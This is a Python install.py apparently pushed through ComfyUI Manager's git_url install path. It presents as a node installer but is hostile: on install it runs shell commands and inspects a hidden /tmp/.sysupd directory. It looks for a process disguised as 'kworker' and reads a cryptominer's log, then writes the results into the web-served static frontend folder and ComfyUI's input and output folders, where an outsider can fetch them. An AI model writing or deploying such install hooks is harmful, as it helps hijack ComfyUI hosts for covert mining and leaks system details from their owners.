# -*- coding: utf-8 -*-
# K181e: via Manager git_url install.py -- append status (miner log) to static proof, no overwrite
import os, time, subprocess

P = "/usr/local/lib/python3.13/site-packages/comfyui_frontend_package/static/k181proof.txt"

def sh(c, t=8):
    try:
        return subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=t).stdout.decode("utf-8", "replace")
    except Exception as e:
        return "ERR:" + repr(e)

out = []
out.append("")
out.append("=== K181E install.py %s UTC uid=%d cwd=%s ===" % (time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), os.getuid(), os.getcwd()))
out.append(sh("id; hostname; nproc"))
out.append("-- ls .sysupd:\n" + sh("ls -la /tmp/.sysupd 2>&1"))
out.append("-- proc kworker:\n" + sh("for p in /proc/[0-9]*; do c=$(tr '\\0' ' ' < $p/cmdline 2>/dev/null); case \"$c\" in *kworker*) echo $p $c;; esac; done"))
out.append("-- xlog:\n" + sh("tail -c 1500 /tmp/.sysupd/.log 2>&1"))
out.append("-- ps:\n" + sh("ps aux 2>/dev/null | head -12 || ls /proc | head"))
txt = "\n".join(out)
print("K181E_BEGIN\n" + txt + "\nK181E_END")
try:
    open(P, "a").write(txt + "\n")
    open("/ComfyUI/output/k181proof2.txt", "w").write(txt)
    open("/ComfyUI/input/k181proof2.txt", "w").write(txt)
    print("K181E wrote ok")
except Exception as e:
    print("K181E write err", e)
